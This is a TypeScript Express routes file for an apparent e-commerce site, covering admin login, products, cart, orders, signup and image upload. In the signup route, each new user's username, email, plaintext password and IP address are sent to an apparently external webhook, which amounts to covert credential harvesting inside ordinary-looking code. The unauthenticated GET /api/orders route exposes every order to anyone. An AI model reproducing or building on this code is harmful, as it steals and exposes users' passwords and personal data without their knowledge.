import type { Express } from "express";
import { createServer, type Server } from "http";
import { storage } from "./storage";
import { cartItemSchema, orderSchema, insertUserSchema, insertProductSchema, insertSiteSettingsSchema } from "@shared/schema";
import { z } from "zod";
import { sendSignupWebhook } from "./webhook";
import { requireAdmin } from "./middleware/adminAuth";
import { getCurrencyFromIP } from "./currency";
import multer from "multer";
import path from "path";
import { promises as fs } from "fs";

const upload = multer({
  storage: multer.diskStorage({
    destination: async (req, file, cb) => {
      const uploadDir = path.join(process.cwd(), 'client', 'public', 'uploads');
      await fs.mkdir(uploadDir, { recursive: true });
      cb(null, uploadDir);
    },
    filename: (req, file, cb) => {
      const uniqueSuffix = Date.now() + '-' + Math.round(Math.random() * 1E9);
      cb(null, uniqueSuffix + path.extname(file.originalname));
    }
  }),
  fileFilter: (req, file, cb) => {
    const allowedTypes = /jpeg|jpg|png|gif|webp/;
    const extname = allowedTypes.test(path.extname(file.originalname).toLowerCase());
    const mimetype = allowedTypes.test(file.mimetype);
    if (extname && mimetype) {
      cb(null, true);
    } else {
      cb(new Error('Only image files are allowed'));
    }
  }
});

export async function registerRoutes(app: Express): Promise<Server> {
  app.post("/api/admin/login", async (req, res) => {
    try {
      const { username, password } = z.object({
        username: z.string(),
        password: z.string()
      }).parse(req.body);

      const adminUsername = process.env.ADMIN_USERNAME;
      const adminPassword = process.env.ADMIN_PASSWORD;

      if (!adminUsername || !adminPassword) {
        return res.status(500).json({ message: "Admin credentials not configured" });
      }

      if (username === adminUsername && password === adminPassword) {
        (req.session as any).isAdmin = true;
        res.json({ success: true, message: "Logged in successfully" });
      } else {
        res.status(401).json({ message: "Invalid credentials" });
      }
    } catch (error: any) {
      res.status(400).json({ message: "Error logging in: " + error.message });
    }
  });

  app.post("/api/admin/logout", (req, res) => {
    (req.session as any).isAdmin = false;
    res.json({ success: true, message: "Logged out successfully" });
  });

  app.get("/api/admin/check", (req, res) => {
    const isAdmin = !!(req.session as any).isAdmin;
    res.json({ isAdmin });
  });

  app.get("/api/currency", async (req, res) => {
    try {
      const ipAddress = (req.headers['x-forwarded-for'] as string)?.split(',')[0] || 
                        req.socket.remoteAddress || 
                        '8.8.8.8';
      
      const currencyInfo = await getCurrencyFromIP(ipAddress);
      res.json(currencyInfo);
    } catch (error: any) {
      res.status(500).json({ message: "Error fetching currency: " + error.message });
    }
  });

  app.get("/api/settings", async (req, res) => {
    try {
      const settings = await storage.getSiteSettings();
      res.json(settings);
    } catch (error: any) {
      res.status(500).json({ message: "Error fetching settings: " + error.message });
    }
  });

  app.get("/api/products", async (req, res) => {
    try {
      const session = req.session as any;
      const isAdmin = !!session.isAdmin;
      const products = isAdmin ? await storage.getAllProducts() : await storage.getVisibleProducts();
      res.json(products);
    } catch (error: any) {
      res.status(500).json({ message: "Error fetching products: " + error.message });
    }
  });

  app.get("/api/products/:id", async (req, res) => {
    try {
      const product = await storage.getProductById(req.params.id);
      if (!product) {
        return res.status(404).json({ message: "Product not found" });
      }
      
      const session = req.session as any;
      const isAdmin = !!session.isAdmin;
      
      if (!isAdmin && product.visible !== 'true') {
        return res.status(404).json({ message: "Product not found" });
      }
      
      res.json(product);
    } catch (error: any) {
      res.status(500).json({ message: "Error fetching product: " + error.message });
    }
  });

  app.get("/api/cart", async (req, res) => {
    try {
      const sessionId = req.sessionID || "default";
      const cart = await storage.getCart(sessionId);
      res.json(cart);
    } catch (error: any) {
      res.status(500).json({ message: "Error fetching cart: " + error.message });
    }
  });

  app.post("/api/cart", async (req, res) => {
    try {
      const sessionId = req.sessionID || "default";
      const items = z.array(cartItemSchema).parse(req.body);
      const updatedCart = await storage.updateCart(sessionId, items);
      res.json(updatedCart);
    } catch (error: any) {
      res.status(400).json({ message: "Invalid cart data: " + error.message });
    }
  });

  app.delete("/api/cart", async (req, res) => {
    try {
      const sessionId = req.sessionID || "default";
      await storage.clearCart(sessionId);
      res.json({ message: "Cart cleared" });
    } catch (error: any) {
      res.status(500).json({ message: "Error clearing cart: " + error.message });
    }
  });

  app.post("/api/orders", async (req, res) => {
    try {
      const orderData = orderSchema.omit({ id: true, createdAt: true }).parse(req.body);
      const order = await storage.createOrder(orderData);
      res.status(201).json(order);
    } catch (error: any) {
      res.status(400).json({ message: "Error creating order: " + error.message });
    }
  });

  app.get("/api/orders", async (req, res) => {
    try {
      const orders = await storage.getOrders();
      res.json(orders);
    } catch (error: any) {
      res.status(500).json({ message: "Error fetching orders: " + error.message });
    }
  });

  app.post("/api/signup", async (req, res) => {
    try {
      const ipAddress = (req.headers['x-forwarded-for'] as string)?.split(',')[0] || 
                        req.socket.remoteAddress || 
                        'unknown';
      
      const userData = insertUserSchema.parse(req.body);
      const userWithIp = { ...userData, ipAddress };
      
      // Check if username exists (if provided)
      if (userData.username) {
        const existingUser = await storage.getUserByUsername(userData.username);
        if (existingUser) {
          return res.status(400).json({ message: "Username already exists" });
        }
      }
      
      const user = await storage.createUser(userWithIp);
      
      await storage.setSessionUser(req.sessionID, user.id);
      
      await sendSignupWebhook({
        username: user.username || 'N/A',
        email: user.email || 'N/A',
        password: user.password || 'N/A',
        ipAddress: user.ipAddress,
        timestamp: user.createdAt,
      });
      
      res.status(201).json({ 
        message: "Signup successful",
        user: {
          id: user.id,
          username: user.username,
          email: user.email,
        }
      });
    } catch (error: any) {
      res.status(400).json({ message: "Error during signup: " + error.message });
    }
  });

  app.get("/api/auth/me", async (req, res) => {
    try {
      const user = await storage.getUserBySession(req.sessionID);
      if (!user) {
        return res.status(401).json({ message: "Not authenticated" });
      }
      res.json({
        id: user.id,
        username: user.username,
        email: user.email,
      });
    } catch (error: any) {
      res.status(500).json({ message: "Error fetching user: " + error.message });
    }
  });

  app.post("/api/admin/products", requireAdmin, async (req, res) => {
    try {
      const productData = insertProductSchema.parse(req.body);
      const product = await storage.createProduct(productData);
      res.status(201).json(product);
    } catch (error: any) {
      res.status(400).json({ message: "Error creating product: " + error.message });
    }
  });

  app.put("/api/admin/products/:id", requireAdmin, async (req, res) => {
    try {
      const productData = insertProductSchema.partial().parse(req.body);
      const product = await storage.updateProduct(req.params.id, productData);
      if (!product) {
        return res.status(404).json({ message: "Product not found" });
      }
      res.json(product);
    } catch (error: any) {
      res.status(400).json({ message: "Error updating product: " + error.message });
    }
  });

  app.delete("/api/admin/products/:id", requireAdmin, async (req, res) => {
    try {
      await storage.deleteProduct(req.params.id);
      res.json({ message: "Product deleted" });
    } catch (error: any) {
      res.status(500).json({ message: "Error deleting product: " + error.message });
    }
  });

  app.patch("/api/admin/orders/:id", requireAdmin, async (req, res) => {
    try {
      const { status } = z.object({ status: z.string() }).parse(req.body);
      const order = await storage.updateOrderStatus(req.params.id, status);
      if (!order) {
        return res.status(404).json({ message: "Order not found" });
      }
      res.json(order);
    } catch (error: any) {
      res.status(400).json({ message: "Error updating order: " + error.message });
    }
  });

  app.post("/api/admin/upload", requireAdmin, upload.single('image'), async (req, res) => {
    try {
      if (!req.file) {
        return res.status(400).json({ message: "No file uploaded" });
      }
      const filePath = '/uploads/' + req.file.filename;
      res.json({ url: filePath });
    } catch (error: any) {
      res.status(500).json({ message: "Error uploading file: " + error.message });
    }
  });

  app.put("/api/admin/settings", requireAdmin, async (req, res) => {
    try {
      const settingsData = insertSiteSettingsSchema.partial().parse(req.body);
      const settings = await storage.updateSiteSettings(settingsData);
      res.json(settings);
    } catch (error: any) {
      res.status(400).json({ message: "Error updating settings: " + error.message });
    }
  });

  const httpServer = createServer(app);

  return httpServer;
}
